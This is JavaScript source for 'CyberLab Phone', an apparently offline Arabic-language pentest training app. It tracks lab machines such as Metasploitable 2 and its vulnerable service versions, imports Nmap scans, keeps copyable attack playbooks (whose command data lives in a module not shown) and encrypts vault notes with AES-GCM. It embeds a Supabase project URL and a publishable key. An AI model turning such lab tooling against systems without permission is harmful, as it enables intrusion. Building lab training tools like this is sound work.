/* CyberLab Phone v2.15.1 - lab assistant + network scan import + encrypted
   vault in one offline phone app. Data lives in localStorage; vault notes
   are AES-256-GCM encrypted (native bridge in the APK, WebCrypto in a
   browser). Only use the lab/scan features on machines and networks you
   own or are explicitly allowed to test. */
(function () {
  'use strict';
  var L = window.CLLogic;
  var KEY = 'cyberLabPhone.v1';
  var AUTH_KEY = 'cyberLabAuth.v1';
  /* Supabase project settings (public client values only). Fill these two
     after creating the project; never put a service_role key here. */
  var SUPABASE_URL = 'https://ielgxaigvvcvnefszllo.supabase.co';
  var SUPABASE_ANON_KEY = 'sb_publishable_MOwSWw5ovTqybEUHVtVXRQ_ld1GsMKG';
  var VIEWS = [
    { id: 'dashboard', label: 'الرئيسية', icon: '⌂', sub: 'اللاب والفحص والخزنة في نظرة واحدة' },
    { id: 'machines', label: 'اللاب', icon: '▦', sub: 'الماشينز وخطوات الهجوم والتقارير' },
    { id: 'scan', label: 'الفحص', icon: '◎', sub: 'استورد نتيجة Nmap وحلّل المخاطر' },
    { id: 'commands', label: 'الأوامر', icon: '>_', sub: 'مكتبة أوامر جاهزة للنسخ' },
    { id: 'vault', label: 'الخزنة', icon: '🔒', sub: 'ملاحظات وتقارير مشفرة بكلمة مرورك' },
    { id: 'achievements', label: 'إنجازاتي', icon: '🏅', sub: 'شاراتك وتقدمك في اللاب' },
    { id: 'profile', label: 'بروفايلي', icon: '👤', sub: 'اسمك ومستواك وXP بتاعك' },
    { id: 'leaderboard', label: 'الليدربورد', icon: '🏆', sub: 'ترتيب مستخدمي CyberLab' },
    { id: 'settings', label: 'الإعدادات', icon: '⚙', sub: 'البروفايل والبيانات' }
  ];
  var STATUSES = { todo: 'لسه ما بدأتش', doing: 'شغال عليها', rooted: 'خلصتها ✓' };
  var DIFFS = ['سهلة', 'متوسطة', 'صعبة'];

  function uid() { return Date.now().toString(36) + Math.random().toString(36).slice(2, 8); }
  function esc(s) {
    return String(s == null ? '' : s).replace(/[&<>"']/g, function (c) {
      return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
    });
  }
  function today() { return new Date().toISOString().slice(0, 10); }

  function stepsFromPlaybooks(services) {
    var steps = [];
    L.playbooksFor(services).forEach(function (pb) {
      pb.steps.forEach(function (s) {
        steps.push({ id: uid(), playbook: pb.title, title: s.title, cmd: s.cmd,
          expect: s.expect || '', done: false, note: '' });
      });
    });
    return steps;
  }

  function linuxMachine() {
    var steps = [];
    L.LINUX_PLAYBOOKS.forEach(function (sec) {
      sec.steps.forEach(function (st) {
        steps.push({ id: uid(), playbook: sec.title, title: st.title,
          cmd: st.cmd, expect: st.expect || '', done: false, note: '' });
      });
    });
    return {
      id: 'linux', name: '🐧 Linux', ip: '', os: 'Linux',
      difficulty: 'مرجع شامل', status: 'todo',
      notes: 'كل أوامر Linux اللي ممكن تحتاجها، متقسمة أقسام. ' +
        'لو أول مرة، ابدأ بدليل المبتدئين فوق وجرّب كل أمر بإيدك.',
      services: [], steps: steps, createdAt: Date.now()
    };
  }

  function famousMachine() {
    var steps = [];
    L.FAMOUS_ATTACKS.forEach(function (sec) {
      sec.steps.forEach(function (st) {
        steps.push({ id: uid(), playbook: sec.title, title: st[0],
          cmd: st[1] || '', expect: st[2] || '', done: false, note: '' });
      });
    });
    return {
      id: 'famous', name: '💥 أشهر الهجمات', ip: '192.168.56.101',
      os: 'تاريخ + تطبيق في اللاب', difficulty: 'متوسطة', status: 'todo',
      notes: 'أشهر الهجمات اللي حصلت فعلًا، متقسمة حسب النوع: ويب ' +
        'وشبكات وكلمات مرور ونظام ومالوير وهندسة اجتماعية. كل هجوم ' +
        'فيه القصة والأوامر عشان تطبق التقنية على ماشين اللاب بتاعتك ' +
        'بس، والدفاع. الـIP اللي في الأوامر هو ماشين اللاب، عدّله لو ' +
        'ماشينك عنوانها مختلف. وكل هجوم عنده خريطة لاب: هتنفذها على إيه ' +
        'ولينك تنزيل رسمي أو Room جاهزة أو تقرير دراسة.',
      services: [], steps: steps, createdAt: Date.now()
    };
  }

  function helperSteps(rows) {
    return (rows || []).map(function (st) {
      return { id: uid(), playbook: st[0], title: st[1], cmd: st[2] || '',
        expect: st[3] || '', done: false, note: '' };
    });
  }
  function ctfMachine() {
    return {
      id: 'ctf', name: '🏁 تحديات CTF', ip: '', os: 'تحديات وأعلام',
      difficulty: 'متدرجة', status: 'todo',
      notes: 'حل التحديات واكسب نقاط. كل تحدية ليها علم (flag) ' +
        'وتلميح لو وقفت. تقدمك بيتحفظ هنا.',
      services: [], steps: helperSteps(L.CTF_HELP_STEPS), createdAt: Date.now()
    };
  }

  function defenseMachine() {
    var steps = [];
    L.DEFENSE_PLAYBOOKS.forEach(function (sec) {
      sec.steps.forEach(function (st) {
        steps.push({ id: uid(), playbook: sec.title, title: st[0],
          cmd: st[1] || '', expect: st[2] || '', done: false, note: '' });
      });
    });
    return {
      id: 'defense', name: '🛡️ كشف الهجمات والتعامل معاها', ip: '',
      os: 'دفاع واستجابة', difficulty: 'متوسطة', status: 'todo',
      notes: 'إزاي تكتشف الهجمات على جهازك أو سيرفرك وتتعامل معاها: ' +
        'علامات الاختراق، قراءة اللوجز، الجدار الناري، والاستجابة ' +
        'للحوادث خطوة بخطوة.',
      services: [], steps: steps, createdAt: Date.now()
    };
  }

  function toolsMachine() {
    return {
      id: 'tools', name: '🧰 أدوات سريعة', ip: '', os: 'أدوات يومية',
      difficulty: 'سهلة', status: 'todo',
      notes: 'أدوات هتحتاجها وانت شغال: ترميز وفك ترميز، تعريف نوع ' +
        'الهاش، قوة كلمة المرور وتوليد كلمات مرور قوية. كلها بتشتغل ' +
        'على جهازك بس.',
      services: [], steps: helperSteps(L.TOOLS_CMD_STEPS), createdAt: Date.now()
    };
  }

  function ccnaMachine() {
    var steps = [];
    L.CCNA_PLAYBOOKS.forEach(function (sec) {
      sec.steps.forEach(function (st) {
        steps.push({ id: uid(), playbook: sec.title, title: st[0],
          cmd: st[1] || '', expect: st[2] || '', done: false, note: '' });
      });
    });
    return {
      id: 'ccna', name: '🌐 شبكات CCNA', ip: '', os: 'شبكات وأساسيات',
      difficulty: 'متوسطة', status: 'todo',
      notes: 'أساسيات الشبكات من CCNA متقسمة أقسام: OSI وعناوين IP ' +
        'وSubnetting بأمثلة محلولة، سويتشينج وVLAN، راوتنج، NAT وDHCP، ' +
        'ACL، أوامر سيسكو، وايرلس، تشخيص أعطال وأمان شبكة.',
      services: [], steps: steps, createdAt: Date.now()
    };
  }

  function msfMachine() {
    var steps = [];
    L.MSF_PLAYBOOKS.forEach(function (sec) {
      sec.steps.forEach(function (st) {
        steps.push({ id: uid(), playbook: sec.title, title: st[0],
          cmd: st[1] || '', expect: st[2] || '', done: false, note: '' });
      });
    });
    return {
      id: 'msf', name: '💀 Metasploit', ip: '192.168.56.101',
      os: 'إطار هجوم للاب', difficulty: 'متوسطة', status: 'todo',
      notes: 'Metasploit بالتفصيل: الأساسيات والبحث والإعدادات ' +
        'والـpayloads وmsfvenom والجلسات وأوامر Meterpreter ' +
        'والموديولات المساعدة وهجمات اللاب المشهورة وحل المشاكل. ' +
        'التطبيق على ماشينز اللاب بتاعتك بس.',
      services: [], steps: steps, createdAt: Date.now()
    };
  }

  function burpMachine() {
    var steps = [];
    L.BURP_PLAYBOOKS.forEach(function (sec) {
      sec.steps.forEach(function (st) {
        steps.push({ id: uid(), playbook: sec.title, title: st[0],
          cmd: st[1] || '', expect: st[2] || '', done: false, note: '' });
      });
    });
    return {
      id: 'burp', name: '🟠 Burp Suite', ip: '',
      os: 'اختبار أمان ويب', difficulty: 'متوسطة', status: 'todo',
      notes: 'Burp Suite من الصفر: ربط المتصفح والشهادة، Proxy وRepeater وIntruder، وهجمات ويب تطبيقية على لابات آمنة بس (DVWA وJuice Shop وPortSwigger Academy). ممنوع على أي موقع حقيقي من غير تصريح مكتوب.',
      services: [], steps: steps, createdAt: Date.now()
    };
  }

  function badgesMachine() {
    return {
      id: 'badges', name: '🏅 إنجازاتي', ip: '', os: 'شارات وتقدم',
      difficulty: 'متدرجة', status: 'todo',
      notes: 'شارات بتتكسب من شغلك الحقيقي: خطوات تخلصها، ماشينز ' +
        'تكملها، ونقاط CTF تجمعها. كل شارة بتتفتح لوحدها لما تحقق شرطها.',
      services: [], steps: [], createdAt: Date.now()
    };
  }

  function seedState() {
    var services = [
      { port: 21, protocol: 'tcp', service: 'ftp', version: 'vsftpd 2.3.4' },
      { port: 22, protocol: 'tcp', service: 'ssh', version: 'OpenSSH 4.7p1 Debian' },
      { port: 23, protocol: 'tcp', service: 'telnet', version: 'Linux telnetd' },
      { port: 80, protocol: 'tcp', service: 'http', version: 'Apache httpd 2.2.8' },
      { port: 139, protocol: 'tcp', service: 'netbios-ssn', version: 'Samba smbd 3.0.20' },
      { port: 445, protocol: 'tcp', service: 'netbios-ssn', version: 'Samba smbd 3.0.20' },
      { port: 3306, protocol: 'tcp', service: 'mysql', version: 'MySQL 5.0.51a' },
      { port: 5900, protocol: 'tcp', service: 'vnc', version: 'VNC protocol 3.3' }
    ];
    return {
      version: 1,
      profile: { name: 'إبراهيم', title: 'Cybersecurity Track', bio: '' },
      settings: { theme: 'matrix', graphics: 'balanced', lang: 'ar',
        link: { host: '', token: '', target: '192.168.56.101', profile: 'full' },
        linuxMachineV1: true, famousAttacksV1: true, ctfV1: true,
        defenseV1: true, toolsV1: true, ccnaV1: true, msfV1: true, burpV1: true, badgesV1: true,
        commandsV29: true, famousV210: true, famousLabMapV211: true,
        ctfSolved: [] },
      machines: [{
        id: uid(), name: 'Metasploitable 2', ip: '192.168.56.101', os: 'Linux (Ubuntu)',
        difficulty: 'سهلة', status: 'doing', notes: 'ماشين اللاب الأساسية بتاعة السكاشن.',
        services: services, steps: stepsFromPlaybooks(services), createdAt: Date.now()
      }, linuxMachine(), famousMachine(), ctfMachine(), defenseMachine(), toolsMachine(), ccnaMachine(), msfMachine(), burpMachine()],
      vault: { verifier: null, notes: [], count: 0 }
    };
  }


  /* v2.9.0: merge newly added commands into machines the user already
     has, in canonical section order, preserving done flags, notes, ids
     and any custom steps (custom steps stay after their section). */
  function mergeDesiredSteps(machine, desired) {
    var used = {};
    var merged = desired.map(function (want) {
      var found = null;
      machine.steps.forEach(function (st, i) {
        if (!found && !used[i] && st.playbook === want.playbook &&
            st.title === want.title) { found = st; used[i] = true; }
      });
      if (found) {
        found.cmd = want.cmd; found.expect = want.expect;
        return found;
      }
      return want;
    });
    machine.steps.forEach(function (st, i) {
      if (used[i]) return;
      var at = -1;
      merged.forEach(function (m2, j) { if (m2.playbook === st.playbook) at = j; });
      if (at >= 0) merged.splice(at + 1, 0, st); else merged.push(st);
    });
    machine.steps = merged;
  }
  function mergeCommandsV29(s) {
    var builders = { linux: linuxMachine, famous: famousMachine,
      ctf: ctfMachine, defense: defenseMachine, tools: toolsMachine,
      ccna: ccnaMachine, msf: msfMachine, burp: burpMachine };
    var playbookTitles = L.PLAYBOOKS.map(function (pb) { return pb.title; });
    s.machines.forEach(function (m) {
      if (builders[m.id]) { mergeDesiredSteps(m, builders[m.id]().steps); return; }
      var isLab = (m.services && m.services.length) || m.steps.some(function (st) {
        return playbookTitles.indexOf(st.playbook) !== -1;
      });
      if (isLab) mergeDesiredSteps(m, stepsFromPlaybooks(m.services));
    });
  }

  function normalizeState(raw) {
    var s = seedState();
    if (!raw || typeof raw !== 'object') return s;
    s.profile = Object.assign(s.profile, raw.profile || {});
    s.settings = Object.assign(s.settings, raw.settings || {});
    /* v2.7.0: generic themes became cyber themes; keep the user's pick
       by moving it to the closest cyber theme in spirit/color. */
    var legacyThemes = { emerald: 'matrix', violet: 'kali', ocean: 'soc',
      sunset: 'thm', neon: 'cyberpunk', magenta: 'cyberpunk',
      gold: 'amber', light: 'soc' };
    if (legacyThemes[s.settings.theme]) s.settings.theme = legacyThemes[s.settings.theme];
    if (['matrix', 'kali', 'htb', 'thm', 'fsociety', 'cyberpunk', 'soc', 'amber']
        .indexOf(s.settings.theme) === -1) s.settings.theme = 'matrix';
    if (['low', 'balanced', 'high'].indexOf(s.settings.graphics) === -1) s.settings.graphics = 'balanced';
    s.settings.link = Object.assign(
      { host: '', token: '', target: '192.168.56.101', profile: 'full' },
      (raw.settings && raw.settings.link) || {});
    if (['quick', 'full', 'ping'].indexOf(s.settings.link.profile) === -1) {
      s.settings.link.profile = 'full';
    }
    /* v2.15: laptop token is session-only, never persisted/synced. */
    s.settings.link.token = '';
    ['name', 'title', 'bio'].forEach(function (k) {
      s.profile[k] = String(s.profile[k] || '').slice(0, 500);
    });
    s.machines = (Array.isArray(raw.machines) ? raw.machines.slice(0, 100) : [])
      .filter(function (m) { return m && typeof m === 'object'; })
      .map(function (m) {
        m.id = (typeof m.id === 'string' &&
          /^[A-Za-z0-9][A-Za-z0-9._-]{0,79}$/.test(m.id)) ? m.id : uid();
        m.name = String(m.name || 'ماشين من غير اسم').slice(0, 120);
        m.ip = String(m.ip || '').slice(0, 64);
        m.os = String(m.os || '').slice(0, 120);
        if (DIFFS.indexOf(m.difficulty) === -1) m.difficulty = 'متوسطة';
        if (!STATUSES[m.status]) m.status = 'todo';
        m.notes = String(m.notes || '').slice(0, 4000);
        m.services = (Array.isArray(m.services) ? m.services.slice(0, 256) : [])
          .map(function (svc) {
            svc = svc || {};
            return { port: Math.min(65535, Math.max(0, Number(svc.port) || 0)),
              protocol: String(svc.protocol || 'tcp').slice(0, 16),
              service: String(svc.service || '').slice(0, 100),
              version: String(svc.version || '').slice(0, 300) };
          }).filter(function (svc) { return svc.port > 0; });
        m.steps = (Array.isArray(m.steps) ? m.steps.slice(0, 500) : [])
          .map(function (st) {
            st = st || {};
            return { id: (typeof st.id === 'string' &&
                /^[A-Za-z0-9][A-Za-z0-9._-]{0,79}$/.test(st.id)) ? st.id : uid(),
              playbook: String(st.playbook || '').slice(0, 200),
              title: String(st.title || '').slice(0, 300),
              cmd: String(st.cmd || '').slice(0, 2000),
              expect: String(st.expect || '').slice(0, 1000),
              done: !!st.done, note: String(st.note || '').slice(0, 2000) };
          });
        m.createdAt = Number(m.createdAt) || Date.now();
        return m;
      });
    var seenMachineIds = {};
    s.machines = s.machines.filter(function (m) {
      if (seenMachineIds[m.id]) return false;
      seenMachineIds[m.id] = true; return true;
    });
    if (!(raw.settings && raw.settings.linuxMachineV1)) {
      s.settings.linuxMachineV1 = true;
      if (!s.machines.some(function (m) { return m.id === 'linux'; })) {
        s.machines.push(linuxMachine());
      }
    }
    if (!(raw.settings && raw.settings.famousAttacksV1)) {
      s.settings.famousAttacksV1 = true;
      if (!s.machines.some(function (m) { return m.id === 'famous'; })) {
        s.machines.push(famousMachine());
      }
    }
    if (!(raw.settings && raw.settings.ctfV1)) {
      s.settings.ctfV1 = true;
      if (!s.machines.some(function (m) { return m.id === 'ctf'; })) {
        s.machines.push(ctfMachine());
      }
    }
    s.settings.ctfSolved = (raw.settings && Array.isArray(raw.settings.ctfSolved))
      ? raw.settings.ctfSolved.filter(function (x) { return typeof x === 'string'; })
      : [];
    if (!(raw.settings && raw.settings.defenseV1)) {
      s.settings.defenseV1 = true;
      if (!s.machines.some(function (m) { return m.id === 'defense'; })) {
        s.machines.push(defenseMachine());
      }
    }
    if (!(raw.settings && raw.settings.toolsV1)) {
      s.settings.toolsV1 = true;
      if (!s.machines.some(function (m) { return m.id === 'tools'; })) {
        s.machines.push(toolsMachine());
      }
    }
    if (!(raw.settings && raw.settings.ccnaV1)) {
      s.settings.ccnaV1 = true;
      if (!s.machines.some(function (m) { return m.id === 'ccna'; })) {
        s.machines.push(ccnaMachine());
      }
    }
    if (!(raw.settings && raw.settings.msfV1)) {
      s.settings.msfV1 = true;
      if (!s.machines.some(function (m) { return m.id === 'msf'; })) {
        s.machines.push(msfMachine());
      }
    }
    if (!(raw.settings && raw.settings.burpV1)) {
      s.settings.burpV1 = true;
      if (!s.machines.some(function (m) { return m.id === 'burp'; })) {
        s.machines.push(burpMachine());
      }
    }
    s.machines = s.machines.filter(function (m) { return m.id !== 'badges'; });
    if (!(raw.settings && raw.settings.commandsV29)) {
      s.settings.commandsV29 = true;
      mergeCommandsV29(s);
    }
    /* v2.10.0: famous attacks regrouped by type + 16 new attacks.
       Merge into the existing machine in canonical order, preserving
       done flags, notes, ids, custom steps and machine order. */
    if (!(raw.settings && raw.settings.famousV210)) {
      s.settings.famousV210 = true;
      var famousExisting = s.machines.find(function (m) { return m.id === 'famous'; });
      if (famousExisting) mergeDesiredSteps(famousExisting, famousMachine().steps);
    }
    /* v2.11.0: lab map + official download/room/report link per famous
       attack. Maps render from logic data, not stored steps, so done
       flags, notes, custom steps, order and categories are preserved. */
    if (!(raw.settings && raw.settings.famousLabMapV211)) {
      s.settings.famousLabMapV211 = true;
    }
    if (raw.vault && typeof raw.vault === 'object') {
      function cleanBox(box) {
        if (!box || typeof box !== 'object') return null;
        var out = { salt: String(box.salt || ''), iv: String(box.iv || ''),
          data: String(box.data || ''),
          iterations: Math.min(2000000, Math.max(100000,
            Number(box.iterations) || 150000)) };
        return /^[A-Za-z0-9+/=]+$/.test(out.salt) &&
          /^[A-Za-z0-9+/=]+$/.test(out.iv) &&
          /^[A-Za-z0-9+/=]+$/.test(out.data) &&
          out.salt.length <= 128 && out.iv.length <= 128 &&
          out.data.length <= 5000000 ? out : null;
      }
      s.vault.verifier = cleanBox(raw.vault.verifier);
      s.vault.notes = (Array.isArray(raw.vault.notes) ? raw.vault.notes : [])
        .map(function (n) {
          return n && n.id === 'vault-data'
            ? { id: 'vault-data', data: cleanBox(n.data) } : null;
        }).filter(function (n) { return n && n.data; });
      s.vault.count = Math.max(0, Math.min(10000,
        Number(raw.vault.count) || 0));
    }
    return s;
  }

  function loadState() {
    try {
      var raw = localStorage.getItem(KEY);
      if (!raw && window.AndroidBridge && window.AndroidBridge.getMigratedData) {
        // One-time data migration from the pre-sync app origin.
        var migrated = window.AndroidBridge.getMigratedData();
        if (migrated) {
          var restored = normalizeState(JSON.parse(migrated));
          localStorage.setItem(KEY, JSON.stringify(restored));
          if (window.AndroidBridge.ackMigratedData) {
            window.AndroidBridge.ackMigratedData();
          }
          return restored;
        }
      }
      if (!raw) { var s = seedState(); localStorage.setItem(KEY, JSON.stringify(s)); return s; }
      return normalizeState(JSON.parse(raw));
    } catch (e) { return seedState(); }
  }

  var state = loadState();
  var ui = { view: 'dashboard', machineId: null, search: '', cmdSearch: '', cmdMachine: '',
    scanHosts: null, stepSearch: '', collapsedSections: {},
    machineSectionInit: {}, cmdLimit: 60, guideOpen: false,
    ctfHints: {} };
  var vaultSession = { password: null, notes: null, timer: null };

  var suppressSyncSchedule = false;
  var stateRevision = 0;
  var saveTimer = null;
  var saveDirty = false;
  function flushSave() {
    clearTimeout(saveTimer); saveTimer = null;
    if (!saveDirty) return;
    saveDirty = false;
    try { localStorage.setItem(KEY, JSON.stringify(state)); }
    catch (e) { toast(currentLang() === 'en'
      ? 'Could not save on this device; storage may be full'
      : 'مش قادر أحفظ على الجهاز، المساحة ممكن تكون مليانة'); }
  }
  function save(immediate) {
    stateRevision++;
    saveDirty = true;
    clearTimeout(saveTimer);
    if (immediate) flushSave();
    else saveTimer = setTimeout(flushSave, 220);
    if (!suppressSyncSchedule) scheduleSync();
  }
  window.addEventListener('pagehide', flushSave);
  document.addEventListener('visibilitychange', function () {
    if (document.hidden) flushSave();
  });
  function debounce(fn, wait) {
    var timer = null;
    return function () {
      var args = arguments, self = this;
      clearTimeout(timer);
      timer = setTimeout(function () { fn.apply(self, args); }, wait);
    };
  }
  function $(id) { return document.getElementById(id); }
  function machineById(id) { return state.machines.find(function (m) { return m.id === id; }); }

  var toastTimer = null;
  function toast(msg) {
    var el = $('toast');
    el.textContent = trText(msg);
    el.classList.remove('hidden');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(function () { el.classList.add('hidden'); }, 3200);
  }
  function toastAction(msg, label, fn) {
    var el = $('toast');
    el.innerHTML = '';
    var span = document.createElement('span');
    span.textContent = msg;
    var btn = document.createElement('button');
    btn.type = 'button';
    btn.className = 'toast-action';
    btn.textContent = label;
    btn.addEventListener('click', function () {
      clearTimeout(toastTimer);
      el.classList.add('hidden');
      fn();
    });
    el.appendChild(span);
    el.appendChild(btn);
    el.classList.remove('hidden');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(function () { el.classList.add('hidden'); }, 6500);
  }
  function copyText(text, msg) {
    function done() { toast(msg || 'اتنسخ الأمر'); }
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(text).then(done).catch(function () { fallback(); });
    } else fallback();
    function fallback() {
      var ta = document.createElement('textarea');
      ta.value = text;
      ta.style.position = 'fixed';
      ta.style.opacity = '0';
      document.body.appendChild(ta);
      ta.select();
      try { document.execCommand('copy'); done(); }
      catch (e) { toast('النسخ ما اشتغلش، انسخه يدويًا'); }
      ta.remove();
    }
  }
  function downloadText(filename, text, type) {
    if (window.AndroidBridge && window.AndroidBridge.saveFile) {
      window.AndroidBridge.saveFile(filename, text);
      return;
    }
    var blob = new Blob([text], { type: type || 'text/plain;charset=utf-8' });
    var url = URL.createObjectURL(blob);
    var a = document.createElement('a');
    a.href = url; a.download = filename;
    document.body.appendChild(a); a.click(); a.remove();
    setTimeout(function () { URL.revokeObjectURL(url); }, 2000);
  }

  /* ---------- vault crypto ----------
     AES-256-GCM, key from the password with PBKDF2-HMAC-SHA256.
     New boxes use 600k iterations (v2.15); old 150k boxes still open
     and are re-encrypted at 600k after a successful unlock. In the APK
     the native bridge does it; in a browser WebCrypto does. The
     password itself is never stored, only an encrypted verifier. */
  var VERIFIER_TEXT = 'cyberlab-vault-ok';
  var VAULT_KDF_ITERATIONS = 600000;
  function b64encode(buf) {
    var bytes = new Uint8Array(buf), bin = '';
    bytes.forEach(function (b) { bin += String.fromCharCode(b); });
    return btoa(bin);
  }
  function b64decode(str) {
    var bin = atob(str), bytes = new Uint8Array(bin.length);
    for (var i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    return bytes;
  }
  function bridgeCrypto() {
    return (window.AndroidBridge &&
      (window.AndroidBridge.vaultEncryptV2 ||
       window.AndroidBridge.vaultEncrypt))
      ? window.AndroidBridge : null;
  }
  function vaultIterations(box) {
    return Math.min(2000000, Math.max(100000,
      Number(box && box.iterations) || 150000));
  }
  function vaultEncrypt(password, plaintext) {
    var b = bridgeCrypto();
    if (b && b.vaultEncryptV2) {
      try {
        var out = JSON.parse(b.vaultEncryptV2(
          password, plaintext, VAULT_KDF_ITERATIONS));
        if (out && out.data) {
          out.iterations = VAULT_KDF_ITERATIONS;
          return Promise.resolve(out);
        }
      } catch (e) { /* fall through to WebCrypto */ }
    }
    if (!window.crypto || !crypto.subtle) {
      return Promise.reject(new Error('crypto-unavailable'));
    }
    var salt = crypto.getRandomValues(new Uint8Array(16));
    var iv = crypto.getRandomValues(new Uint8Array(12));
    return crypto.subtle.importKey('raw', new TextEncoder().encode(password),
      'PBKDF2', false, ['deriveKey']).then(function (base) {
      return crypto.subtle.deriveKey(
        { name: 'PBKDF2', salt: salt,
          iterations: VAULT_KDF_ITERATIONS, hash: 'SHA-256' },
        base, { name: 'AES-GCM', length: 256 }, false, ['encrypt']);
    }).then(function (key) {
      return crypto.subtle.encrypt({ name: 'AES-GCM', iv: iv }, key,
        new TextEncoder().encode(plaintext));
    }).then(function (cipher) {
      return { salt: b64encode(salt), iv: b64encode(iv),
        data: b64encode(cipher), iterations: VAULT_KDF_ITERATIONS };
    });
  }
  function vaultDecrypt(password, box) {
    var iterations = vaultIterations(box);
    var b = bridgeCrypto();
    if (b && b.vaultDecryptV2) {
      try {
        var out = b.vaultDecryptV2(password, box.salt, box.iv, box.data,
          iterations);
        if (out) return Promise.resolve(out);
        return Promise.reject(new Error('bad-password'));
      } catch (e) { return Promise.reject(new Error('bad-password')); }
    }
    if (!window.crypto || !crypto.subtle) {
      return Promise.reject(new Error('crypto-unavailable'));
    }
    return crypto.subtle.importKey('raw', new TextEncoder().encode(password),
      'PBKDF2', false, ['deriveKey']).then(function (base) {
      return crypto.subtle.deriveKey(
        { name: 'PBKDF2', salt: b64decode(box.salt),
          iterations: iterations, hash: 'SHA-256' },
        base, { name: 'AES-GCM', length: 256 }, false, ['decrypt']);
    }).then(function (key) {
      return crypto.subtle.decrypt(
        { name: 'AES-GCM', iv: b64decode(box.iv) }, key,
        b64decode(box.data));
    }).then(function (plain) { return new TextDecoder().decode(plain); });
  }

  /* ---------- theme / graphics (manual only, never Auto) ---------- */
  var THEMES = [
    { id: 'matrix', label: 'ماتريكس', desc: 'أسود وخضار تيرمينال' },
    { id: 'kali', label: 'كالي', desc: 'أزرق وبنفسجي غامق' },
    { id: 'htb', label: 'هاك ذا بوكس', desc: 'أخضر على كحلي غامق' },
    { id: 'thm', label: 'تراي هاك مي', desc: 'أحمر وكحلي' },
    { id: 'fsociety', label: 'إف سوسايتي', desc: 'أسود وأحمر صريح' },
    { id: 'cyberpunk', label: 'سايبربانك', desc: 'نيون سماوي وماجنتا' },
    { id: 'soc', label: 'فريق الدفاع SOC', desc: 'أزرق دفاعي هادي' },
    { id: 'amber', label: 'كهرماني تيرمينال', desc: 'أسود وكهرماني قديم' }
  ];
  function applyScene() {
    document.body.dataset.theme = state.settings.theme;
    document.body.dataset.graphics = state.settings.graphics;
    var counts = { low: 6, balanced: 14, high: 30 };
    var n = counts[state.settings.graphics] || 24;
    var box = $('particles');
    if (!box) return;
    box.innerHTML = '';
    for (var i = 0; i < n; i++) {
      var p = document.createElement('span');
      p.className = 'particle';
      var size = 2 + Math.random() * 3;
      p.style.width = size + 'px'; p.style.height = size + 'px';
      p.style.left = (Math.random() * 100) + '%';
      p.style.animationDuration = (16 + Math.random() * 22) + 's';
      p.style.animationDelay = (-Math.random() * 24) + 's';
      box.appendChild(p);
    }
  }
  document.addEventListener('visibilitychange', function () {
    document.body.classList.toggle('tab-hidden', document.hidden);
  });

  /* ---------- navigation ---------- */
  /* ---------- language: Arabic / English UI ---------- */
  var I18N_EN = {
    'الرئيسية': 'Home', 'اللاب': 'Lab', 'الفحص': 'Scan',
    'الأوامر': 'Commands', 'الخزنة': 'Vault', 'الإعدادات': 'Settings',
    'إنجازاتي': 'Achievements', 'بروفايلي': 'My profile',
    'الليدربورد': 'Leaderboard',
    'شاراتك وتقدمك في اللاب': 'Your badges and lab progress',
    'اسمك ومستواك وXP بتاعك': 'Your name, level and XP',
    'ترتيب مستخدمي CyberLab': 'CyberLab user rankings',
    'اللاب والفحص والخزنة في نظرة واحدة': 'Lab, scan and vault at a glance',
    'الماشينز وخطوات الهجوم والتقارير': 'Machines, attack steps and reports',
    'استورد نتيجة Nmap وحلّل المخاطر': 'Import Nmap results and analyze risk',
    'مكتبة أوامر جاهزة للنسخ': 'Copy-ready command library',
    'ملاحظات وتقارير مشفرة بكلمة مرورك': 'Notes and reports encrypted with your password',
    'البروفايل والبيانات': 'Profile and data',
    'مساعد اللاب': 'Lab Assistant', 'ماشينز اللاب': 'Lab Machines',
    'تحليل الفحص': 'Scan Analysis', 'مكتبة الأوامر': 'Commands Library',
    'الخزنة المشفرة': 'Encrypted Vault',
    'أهلًا بيك في CyberLab': 'Welcome to CyberLab',
    'كل شغل اللاب في مكان واحد: الماشينز، خطوات الهجوم، تحليل الفحص، والخزنة المشفرة.':
      'All your lab work in one place: machines, attack steps, scan analysis, and the encrypted vault.',
    'ماشينز': 'Machines', 'خطوات خلصت': 'Steps done',
    'تقدم اللاب الكلي': 'Overall lab progress',
    'ماشين جديدة': 'New machine', 'افحص شبكة': 'Scan a network',
    'مكتبة الأوامر': 'Commands library', 'افتح الخزنة': 'Open vault',
    'أحدث الماشينز': 'Latest machines', 'عرض الكل': 'View all',
    'لسه مفيش ماشينز. ضيف أول ماشين من تبويب اللاب.':
      'No machines yet. Add your first machine from the Lab tab.',
    'خدمة': 'services', 'خطوة': 'steps', 'خلصت': 'done',
    '+ ماشين جديدة': '+ New machine',
    'لسه مفيش ماشينز. ضيف ماشين اللاب بتاعتك وابدأ.':
      'No machines yet. Add your lab machine and start.',
    'رجوع للماشينز': 'Back to machines', 'تقرير': 'Report',
    'تعديل': 'Edit', 'حذف': 'Delete', 'حذف الماشين': 'Delete machine',
    'الخدمات': 'Services', 'خطوات الهجوم': 'Attack steps',
    'الأقسام': 'Sections', 'أقسام الأوامر': 'Command sections',
    'دور في الخطوات والأوامر...': 'Search steps and commands...',
    '📘 دليل المبتدئين': '📘 Beginner guide',
    'اقفل الدليل': 'Close guide',
    'لسه مفيش خطوات. ضيف خطوة من عندك أو عدّل الماشين عشان تتولد خطوات من الخدمات.':
      'No steps yet. Add your own step or edit the machine to generate steps from services.',
    '+ خطوة من عندي': '+ Add my own step',
    'نسخ الأمر': 'Copy command', 'ملحوظة': 'Note', 'حذف الخطوة': 'Delete step',
    'الحالة': 'Status', 'لسه ما بدأتش': 'Not started',
    'شغال عليها': 'In progress', 'دخلت عليها': 'Got in',
    'خلصتها': 'Completed', 'سهلة': 'Easy', 'متوسطة': 'Medium',
    'صعبة': 'Hard', 'متدرجة': 'Gradual',
    'ربط اللاب': 'Laptop link',
    'شغّل أداة الربط على اللاب (cyberlab_link.py) وبعدين املا البيانات دي عشان تفحص من هنا على طول.':
      'Run the link tool on your laptop (cyberlab_link.py), then fill this in to scan directly from here.',
    'عنوان اللاب': 'Laptop address', 'التوكن': 'Token',
    'الهدف (IP أو شبكة)': 'Target (IP or network)',
    'نوع الفحص': 'Scan type', 'سريع': 'Quick', 'كامل': 'Full',
    'مين شغال بس': 'Ping sweep', 'جرّب الاتصال': 'Test connection',
